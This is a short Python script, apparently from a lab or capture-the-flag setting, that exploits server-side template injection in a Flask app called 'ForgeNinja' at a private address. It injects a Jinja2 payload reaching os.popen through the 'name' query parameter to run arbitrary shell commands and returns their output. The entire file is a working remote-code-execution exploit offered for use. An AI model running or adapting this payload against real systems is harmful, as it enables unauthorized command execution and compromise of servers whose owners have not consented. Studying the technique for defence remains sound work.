#!/usr/bin/env python3
"""SSTI RCE helper for ForgeNinja Flask app on port 3002."""
import argparse
import sys
import urllib.parse
import requests

def run(cmd: str, target: str = "http://172.17.2.217:3002") -> str:
    payload = "{{ self.__init__.__globals__.__builtins__.__import__('os').popen('" + cmd + "').read() }}"
    url = target + "/?name=" + urllib.parse.quote(payload, safe='')
    r = requests.get(url, timeout=30)
    body = r.text
    # strip "Hello " prefix and "!" suffix
    if body.startswith("Hello "):
        body = body[len("Hello "):]
    if body.endswith("!"):
        body = body[:-1]
    return body

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("cmd", nargs="+", help="command to run")
    ap.add_argument("--target", default="http://172.17.2.217:3002")
    args = ap.parse_args()
    cmd = " ".join(args.cmd)
    print(run(cmd, args.target), end="" if run(cmd, args.target).endswith("\n") else "\n")

if __name__ == "__main__":
    main()
